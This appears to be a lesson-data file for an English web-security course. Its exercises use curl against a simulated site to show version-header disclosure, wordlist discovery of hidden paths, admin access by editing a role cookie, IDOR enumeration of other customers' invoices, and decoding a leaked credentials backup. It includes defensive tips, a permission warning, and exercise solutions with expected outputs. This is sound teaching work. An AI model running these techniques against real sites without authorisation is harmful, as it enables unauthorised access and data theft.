(function (CR) {
'use strict';
const tipos = { e: 'explica', p: 'predice', a: 'arregla', r: 'reto', s: 'resumen' };
function ficha([tipo, titulo, texto, codigo, dato, salida, extra]) {
  const paso = { tipo: tipos[tipo], titulo, texto: [texto], codigo, reto: { sitios }, idioma: 'en' };
  if (tipo === 'a' || tipo === 'r') {
    Object.assign(paso, extra, { solucion: dato, salidaEsperada: salida, objetivo: texto,
      pistas: [tipo === 'a' ? 'Run the example and check where it fails.' : 'Try the curl command on its own first and look at what it returns.'] });
  } else if (tipo === 'p') {
    const posicion = (titulo.length % 3);
    const opciones = dato.slice();
    [opciones[0], opciones[posicion]] = [opciones[posicion], opciones[0]];
    Object.assign(paso, salida, { pregunta: 'What will happen when you run the script?', opciones, correcta: posicion, explicacion: texto });
  } else Object.assign(paso, dato);
  return paso;
}
const invoice = (id, customer, amount) => ({ codigo: 200, parametros: { id },
  cuerpo: 'Invoice ' + id + '\nCustomer: ' + customer + '\nAmount: ' + amount + ' EUR\n' });
const sitios = { 'http://harbor.local': {
  '/': { codigo: 200, cabeceras: { 'Content-Type': 'text/html; charset=utf-8', Server: 'nginx/1.18.0', 'X-Powered-By': 'PHP/7.4.3' },
    cuerpo: '<h1>Sailing Club</h1>\n<p>Welcome to the harbor.</p>\n' },
  '/help': { codigo: 200, cuerpo: 'Write to the harbor office.\n' },
  '/admin': { codigo: 403, cuerpo: 'Forbidden.\n' },
  '/panel': [
    { codigo: 200, cookie: { role: 'admin' }, cuerpo: 'Admin panel\nBackup key: anchor-42\n' },
    { codigo: 403, cabeceras: { 'Set-Cookie': 'role=visitor; Path=/' }, cuerpo: 'Access denied: you are role=visitor.\n' }
  ],
  '/invoice': [invoice('5', 'marina', '120'), invoice('6', 'bruno', '75'), invoice('7', 'you', '40'),
    { codigo: 404, cuerpo: 'Invoice not found.\n' }],
  '/backups/': { codigo: 200, cuerpo: 'Index of /backups/\nusers.b64\n' },
  '/backups/users.b64': { codigo: 200, cuerpo: 'YWRtaW46YW5jaG9yLTQyCm1hcmluYTpzYWlsLTE3CmJydW5vOm9hci04OAo=\n' }
} };
const wordlist = 'help\nsecret\nadmin\nblog\npanel\n';
const discover = 'while read r; do\n  curl -I "http://harbor.local/$r" | grep "404" > /dev/null\n  if [ $? -ne 0 ]; then\n    echo "/$r"\n  fi\ndone < paths.txt';
const roles = 'for role in visitor editor admin; do\n  curl -I -b "role=$role" http://harbor.local/panel | grep "^HTTP"\ndone';
const customers = 'for id in 4 5 6 7; do\n  curl "http://harbor.local/invoice?id=$id" | grep Customer\ndone';
const count = 'n=0\nfor id in 1 2 3 4 5 6 7 8; do\n  curl -I "http://harbor.local/invoice?id=$id" | grep "200 OK" > /dev/null\n  if [ $? -eq 0 ]; then\n    n=$((n+1))\n  fi\ndone\necho "$n"';
const audit = 'curl -I http://harbor.local/ | grep Server\ncurl -I -b "role=admin" http://harbor.local/panel | grep "^HTTP"\ncurl http://harbor.local/backups/users.b64 | base64 -d | grep admin';
const datos = [
  ["Telltale headers", [
    ["e","Request the front page","harbor.local is a simulated website, built for practice. Only attack sites you own or have written permission to test. curl shows you the HTML the browser receives.","curl http://harbor.local/",{}],
    ["e","The headers","Before the HTML, the server sends headers. curl -I shows them: here you can see which software it runs and which version.","curl -I http://harbor.local/",{}],
    ["e","Filter what matters","With a pipe and grep you keep one specific header. An old version in plain sight helps someone look up its known flaws.","curl -I http://harbor.local/ | grep X-Powered-By",{}],
    ["p","Head only","The -I option asks for the headers only: the body of the page never arrives.","curl -I http://harbor.local/help",["Only the headers, without the page text","Only the page text","The headers and then the text"],{}],
    ["r","Get the server version","Show only the Server header of the front page at http://harbor.local/.","curl -I http://harbor.local/","curl -I http://harbor.local/ | grep Server","Server: nginx/1.18.0\r\n",{}],
    ["r","Discover hidden paths","paths.txt has common page names. Try each one on http://harbor.local/ and print, with a leading slash, only the ones that do not return 404.","while read r; do\n  echo \"/$r\"\ndone < paths.txt",discover,"/help\n/admin\n/panel\n",{"fs":{"paths.txt":wordlist},"requiere":["while-read","if"]}],
    ["s","Headers cheat sheet","To defend yourself: hide version numbers (server_tokens off in nginx) and remove X-Powered-By.","curl url\ncurl -I url\ncurl -I url | grep Server",{}]
  ]],
  ["Cookies in charge", [
    ["e","The panel turns you away","/panel says you cannot come in. Look at the reason: it tells you which role it thinks you have.","curl http://harbor.local/panel",{}],
    ["e","The cookie you get","The Set-Cookie header stores a piece of data in your browser. Here the server writes you down as a visitor.","curl -I http://harbor.local/panel",{}],
    ["e","Send the cookie back","curl -b sends a cookie with the request, just as the browser does on every visit.","curl -b \"role=visitor\" http://harbor.local/panel",{}],
    ["p","Who decides your role?","The cookie lives on your machine, so you can change it. This server believes it without checking anything.","curl -b \"role=admin\" http://harbor.local/panel",["You get into the admin panel","The server spots the change and blocks you","curl refuses to send the cookie"],{}],
    ["r","Try several roles","Request /panel with the role cookie set to visitor, editor and admin, in that order. Show only the HTTP line of each response.","curl -I http://harbor.local/panel\n",roles,"HTTP/1.1 403 Forbidden\r\nHTTP/1.1 403 Forbidden\r\nHTTP/1.1 200 OK\r\n",{"requiere":["for"]}],
    ["r","Get the key from the panel","Get into the panel as admin and show only the line that contains the word key.","curl http://harbor.local/panel","curl -b \"role=admin\" http://harbor.local/panel | grep key","Backup key: anchor-42\n",{}],
    ["s","Cookies cheat sheet","To defend yourself: keep the role on the server, never in a cookie the visitor can edit.","curl -I url | grep Set-Cookie\ncurl -b \"name=value\" url",{}]
  ]],
  ["Numbers that are not yours", [
    ["e","Your invoice","Whatever follows ? is a parameter. This address asks for invoice 7, which is yours. Always put it in quotes.","curl \"http://harbor.local/invoice?id=7\"",{}],
    ["e","A number that is not yours","Change the 7 to a 6. If the server does not check whose invoice it is, you will see it: that flaw is called IDOR.","curl \"http://harbor.local/invoice?id=6\"",{}],
    ["e","When it does not exist","A number with no invoice returns a different message. That difference reveals which ones exist.","curl \"http://harbor.local/invoice?id=99\"",{}],
    ["p","Which status arrives?","Invoice 99 does not exist, so the server answers with the page-not-found status.","curl -I \"http://harbor.local/invoice?id=99\"",["HTTP/1.1 404 Not Found","HTTP/1.1 200 OK","HTTP/1.1 403 Forbidden"],{}],
    ["r","Whose are they?","Request invoices 4, 5, 6 and 7 in a loop and show only the Customer lines.","curl \"http://harbor.local/invoice?id=7\"\n",customers,"Customer: marina\nCustomer: bruno\nCustomer: you\n",{"requiere":["for"]}],
    ["r","Count the exposed invoices","Try numbers 1 to 8 and print only how many answer 200 OK.","n=0\n",count,"3\n",{"requiere":["for","if"]}],
    ["s","IDOR cheat sheet","To defend yourself: on every request, check that the data belongs to whoever is asking for it.","curl \"url?id=7\"\nfor id in 1 2 3; do\n  curl -I \"url?id=$id\"\ndone",{}]
  ]],
  ["Website audit", [
    ["e","An open folder","Some websites show what is inside a folder. This one has a backup of the users that should never have been there.","curl http://harbor.local/backups/",{}],
    ["r","Final report","Write three commands: 1) the Server header of the front page; 2) the HTTP line of /panel with the cookie role=admin; 3) download /backups/users.b64, decode it with base64 -d and show the admin line.","# Front page, panel and exposed backup",audit,"Server: nginx/1.18.0\r\nHTTP/1.1 200 OK\r\nadmin:anchor-42\n",{}],
    ["s","Audit cheat sheet","Write down each flaw with its fix: hide versions, check permissions on the server, do not publish backups and remember that Base64 is not encryption.","curl -I url\ncurl -b \"role=admin\" url\ncurl \"url?id=6\"\ncurl url | base64 -d",{}]
  ]]
];
const frases = [
  'Read what the server says about itself and look for pages it does not advertise.',
  'Find out what happens when a website trusts a cookie.',
  'Change a parameter and check whether you can see other people\'s data.',
  'Put it all together in an audit and propose the fixes.'
];
function temaWebCiber(titulo, pasos, indice) {
  const proyecto = indice === frases.length - 1;
  const necesita = proyecto ? 'All of the previous topics.' :
    indice === 0 ? 'No previous step.' : datos[indice - 1][0] + '.';
  return { titulo, frase: frases[indice], necesita, proyecto, pasos: pasos.map(ficha) };
}
const temas = datos.map(([titulo, pasos], indice) => temaWebCiber(titulo, pasos, indice));
if (typeof module !== 'undefined') module.exports = temas;
else CR.Idioma.registrar('en', 'webciber', temas);
})(globalThis.CR);
